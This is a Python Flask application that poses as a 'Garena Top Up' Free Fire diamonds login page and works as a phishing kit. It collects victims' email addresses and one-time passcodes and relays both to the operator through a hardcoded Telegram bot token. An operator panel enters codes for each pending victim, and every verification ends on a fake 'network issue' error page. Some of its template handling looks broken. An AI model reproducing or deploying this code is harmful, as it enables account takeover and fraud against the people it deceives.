from flask import Flask, render_template_string, request, redirect, session, jsonify
from flask_sqlalchemy import SQLAlchemy
from datetime import datetime
import os
import random
import requests
import uuid

app = Flask(__name__)
app.secret_key = "garena_otp_secret_2024"

# Database - Render compatible path
basedir = os.path.abspath(os.path.dirname(__file__))
app.config['SQLALCHEMY_DATABASE_URI'] = f'sqlite:///{os.path.join(basedir, "garena_otp.db")}'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False
db = SQLAlchemy(app)

# Telegram Bot Config
BOT_TOKEN = "8977192256:AAGcDSSnUbS9jRESlZTzBEnX5XzCG1B-x7U"
OWNER_ID = 8586849798

# ============ DATABASE MODELS ============
class OtpRequest(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    session_id = db.Column(db.String(100), nullable=False)
    email = db.Column(db.String(200), nullable=False)
    otp = db.Column(db.String(10), nullable=True)
    status = db.Column(db.String(20), default='pending')
    created_at = db.Column(db.DateTime, default=datetime.utcnow)

class OwnerOtp(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    otp = db.Column(db.String(10), nullable=False)
    request_id = db.Column(db.Integer, nullable=False)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)
    is_used = db.Column(db.Boolean, default=False)

# Create tables
with app.app_context():
    db.create_all()

# ============ TELEGRAM FUNCTIONS ============
def send_telegram_message(text):
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        payload = {'chat_id': OWNER_ID, 'text': text, 'parse_mode': 'HTML'}
        requests.post(url, json=payload, timeout=10)
    except:
        pass

# ============ HTML TEMPLATES ============
LOGIN_HTML = """
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>GARENA TOP UP | Login</title>
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Orbitron:wght@400;500;600;700;800;900&display=swap');
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Orbitron', monospace; }
        body { min-height: 100vh; background: linear-gradient(135deg, #0a0a2a, #1a0a3a, #2a1a4a); display: flex; justify-content: center; align-items: center; position: relative; overflow: hidden; }
        body::before { content: ''; position: absolute; width: 200%; height: 200%; background: radial-gradient(circle, rgba(0,255,255,0.1) 0%, transparent 60%); animation: rotate 25s linear infinite; z-index: 0; }
        @keyframes rotate { from { transform: rotate(0deg); } to { transform: rotate(360deg); } }
        .login-card { position: relative; z-index: 1; background: rgba(10, 10, 42, 0.95); backdrop-filter: blur(15px); border-radius: 30px; padding: 50px 45px; width: 100%; max-width: 450px; border: 1px solid rgba(0,255,255,0.3); }
        .logo { text-align: center; margin-bottom: 30px; }
        .logo h1 { font-size: 32px; font-weight: 900; letter-spacing: 4px; background: linear-gradient(135deg, #00ffcc, #0099ff); -webkit-background-clip: text; -webkit-text-fill-color: transparent; }
        .logo p { color: rgba(255,255,255,0.5); font-size: 11px; letter-spacing: 2px; margin-top: 5px; }
        .input-group { margin-bottom: 22px; }
        .input-group input { width: 100%; padding: 15px 20px; background: rgba(255,255,255,0.05); border: 1px solid rgba(0,255,255,0.3); border-radius: 15px; color: white; font-size: 14px; }
        .input-group input:focus { outline: none; border-color: #00ffcc; }
        .btn { width: 100%; padding: 15px; background: linear-gradient(135deg, #00ffcc, #0099ff); border: none; border-radius: 15px; color: #0a0a2a; font-size: 16px; font-weight: 800; cursor: pointer; margin-top: 10px; }
        .btn:hover { transform: translateY(-2px); }
        .error { background: rgba(255,51,102,0.2); border: 1px solid #ff3366; border-radius: 12px; padding: 12px; margin-bottom: 20px; text-align: center; color: #ff6b6b; font-size: 12px; }
        .otp-group { display: flex; gap: 10px; margin-top: 10px; }
        .otp-group input { flex: 3; }
        .otp-group button { flex: 1; margin-top: 0; }
        .footer { text-align: center; margin-top: 30px; font-size: 10px; color: rgba(255,255,255,0.3); }
        .timer { color: #ffaa00; font-size: 12px; text-align: center; margin-top: 15px; }
    </style>
</head>
<body>
    <div class="login-card">
        <div class="logo"><h1>GARENA TOP UP</h1><p>FREE FIRE DIAMONDS</p></div>
        {% if error %}<div class="error">{{ error }}</div>{% endif %}
        <form method="POST" action="/send-otp">
            <div class="input-group"><input type="email" name="email" id="email" placeholder="ENTER EMAIL" required {% if otp_sent %}disabled{% endif %}></div>
            {% if not otp_sent %}<button type="submit" class="btn">SEND OTP</button>{% endif %}
        </form>
        {% if otp_sent %}
        <form method="POST" action="/verify-otp">
            <div class="input-group"><input type="hidden" name="session_id" value="{{ session_id }}"><div class="otp-group"><input type="text" name="otp" id="otp" placeholder="ENTER OTP" maxlength="6" required><button type="submit" class="btn">VERIFY</button></div></div>
        </form>
        <div class="timer">⏱ OTP expires in 5 minutes</div>
        {% endif %}
        <div class="footer"><p>© 2025 GARENA TOP UP</p></div>
    </div>
</body>
</html>
"""

ERROR_HTML = """
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>GARENA TOP UP | Error</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Orbitron', monospace; }
        body { min-height: 100vh; background: linear-gradient(135deg, #0a0a2a, #1a0a3a, #2a1a4a); display: flex; justify-content: center; align-items: center; }
        .error-card { background: rgba(10,10,42,0.95); border-radius: 30px; padding: 50px; text-align: center; border: 1px solid #ff3366; max-width: 500px; margin: 20px; }
        .error-card h1 { color: #ff3366; font-size: 48px; margin-bottom: 20px; }
        .error-card p { color: white; font-size: 16px; margin: 10px 0; }
        .retry-btn { background: linear-gradient(135deg, #ff3366, #9900ff); border: none; padding: 12px 30px; border-radius: 30px; color: white; font-weight: bold; cursor: pointer; margin-top: 20px; }
    </style>
</head>
<body>
    <div class="error-card">
        <h1>⚠️ NETWORK ISSUE</h1>
        <p>🔴 SERVER ERROR</p>
        <p>Please try login again later</p>
        <button class="retry-btn" onclick="location.reload()">RETRY LOGIN</button>
    </div>
</body>
</html>
"""

ADMIN_HTML = """
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>GARENA TOP UP | Admin</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Orbitron', monospace; }
        body { background: linear-gradient(135deg, #0a0a2a, #1a0a3a, #2a1a4a); min-height: 100vh; }
        .navbar { background: rgba(10,10,42,0.95); padding: 15px 30px; display: flex; justify-content: space-between; border-bottom: 1px solid #00ffcc; }
        .navbar h1 { color: #00ffcc; }
        .container { padding: 30px; max-width: 1200px; margin: 0 auto; }
        .section { background: rgba(255,255,255,0.05); border-radius: 20px; padding: 25px; margin-bottom: 30px; border: 1px solid rgba(0,255,255,0.3); }
        .section h2 { color: #00ffcc; margin-bottom: 20px; }
        .request-card { background: rgba(0,0,0,0.3); border-radius: 15px; padding: 15px; margin-bottom: 15px; border-left: 3px solid #ff6600; }
        .request-card p { color: white; margin: 5px 0; font-size: 13px; }
        .request-card .email { color: #00ffcc; font-weight: bold; }
        .otp-input { display: flex; gap: 10px; margin-top: 10px; flex-wrap: wrap; }
        .otp-input input { padding: 10px; background: rgba(255,255,255,0.1); border: 1px solid #00ffcc; border-radius: 8px; color: white; width: 120px; text-align: center; font-size: 18px; }
        .otp-input button { background: linear-gradient(135deg, #00ffcc, #0099ff); border: none; padding: 10px 20px; border-radius: 8px; color: #0a0a2a; font-weight: bold; cursor: pointer; }
        .refresh-btn { background: rgba(255,255,255,0.1); border: 1px solid #00ffcc; padding: 8px 15px; border-radius: 8px; color: #00ffcc; cursor: pointer; margin-bottom: 15px; }
        .no-data { text-align: center; color: rgba(255,255,255,0.5); padding: 30px; }
    </style>
</head>
<body>
    <div class="navbar"><h1>👑 ADMIN PANEL</h1><button class="refresh-btn" onclick="location.reload()">🔄 REFRESH</button></div>
    <div class="container">
        <div class="section">
            <h2>📋 PENDING REQUESTS</h2>
            {% if pending_requests %}
                {% for req in pending_requests %}
                <div class="request-card">
                    <p>📧 <span class="email">{{ req.email }}</span></p>
                    <p>🕐 {{ req.created_at.strftime('%Y-%m-%d %H:%M:%S') }}</p>
                    <form method="POST" action="/admin/submit-otp" class="otp-input">
                        <input type="hidden" name="request_id" value="{{ req.id }}">
                        <input type="text" name="otp" placeholder="OTP" maxlength="6" required>
                        <button type="submit">SEND OTP</button>
                    </form>
                </div>
                {% endfor %}
            {% else %}
                <div class="no-data">📭 No pending requests</div>
            {% endif %}
        </div>
    </div>
    <script>setTimeout(function(){location.reload();},15000);</script>
</body>
</html>
"""

# ============ FLASK ROUTES ============
@app.route('/')
def index():
    return LOGIN_HTML

@app.route('/health')
def health():
    return "OK", 200

@app.route('/send-otp', methods=['POST'])
def send_otp():
    email = request.form.get('email')
    if not email:
        return LOGIN_HTML
    
    session_id = str(uuid.uuid4())
    otp_request = OtpRequest(session_id=session_id, email=email, status='pending')
    db.session.add(otp_request)
    db.session.commit()
    
    send_telegram_message(f"🔔 NEW OTP REQUEST\n📧 Email: {email}\n🆔 ID: {otp_request.id}")
    
    return LOGIN_HTML.replace('{% if otp_sent %}', f'<input type="hidden" name="session_id" value="{session_id}">').replace('{% if otp_sent %}', 'otp_sent', 1)

@app.route('/verify-otp', methods=['POST'])
def verify_otp():
    session_id = request.form.get('session_id')
    user_otp = request.form.get('otp')
    
    otp_request = OtpRequest.query.filter_by(session_id=session_id, status='pending').first()
    if not otp_request:
        return ERROR_HTML
    
    owner_otp = OwnerOtp.query.filter_by(request_id=otp_request.id, otp=user_otp, is_used=False).first()
    
    if owner_otp:
        owner_otp.is_used = True
        otp_request.status = 'verified'
        db.session.commit()
        send_telegram_message(f"✅ OTP VERIFIED\n📧 {otp_request.email}\n🔐 {user_otp}")
        return ERROR_HTML
    else:
        return ERROR_HTML

@app.route('/admin')
def admin_panel():
    pending_requests = OtpRequest.query.filter_by(status='pending').order_by(OtpRequest.created_at.desc()).all()
    return render_template_string(ADMIN_HTML, pending_requests=pending_requests)

@app.route('/admin/submit-otp', methods=['POST'])
def admin_submit_otp():
    request_id = request.form.get('request_id')
    otp = request.form.get('otp')
    
    otp_request = OtpRequest.query.get(request_id)
    if otp_request and otp_request.status == 'pending':
        owner_otp = OwnerOtp(otp=otp, request_id=otp_request.id)
        db.session.add(owner_otp)
        otp_request.status = 'otp_sent'
        db.session.commit()
        send_telegram_message(f"🔐 OTP GENERATED\n📧 {otp_request.email}\n🔑 {otp}")
    
    return redirect('/admin')

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)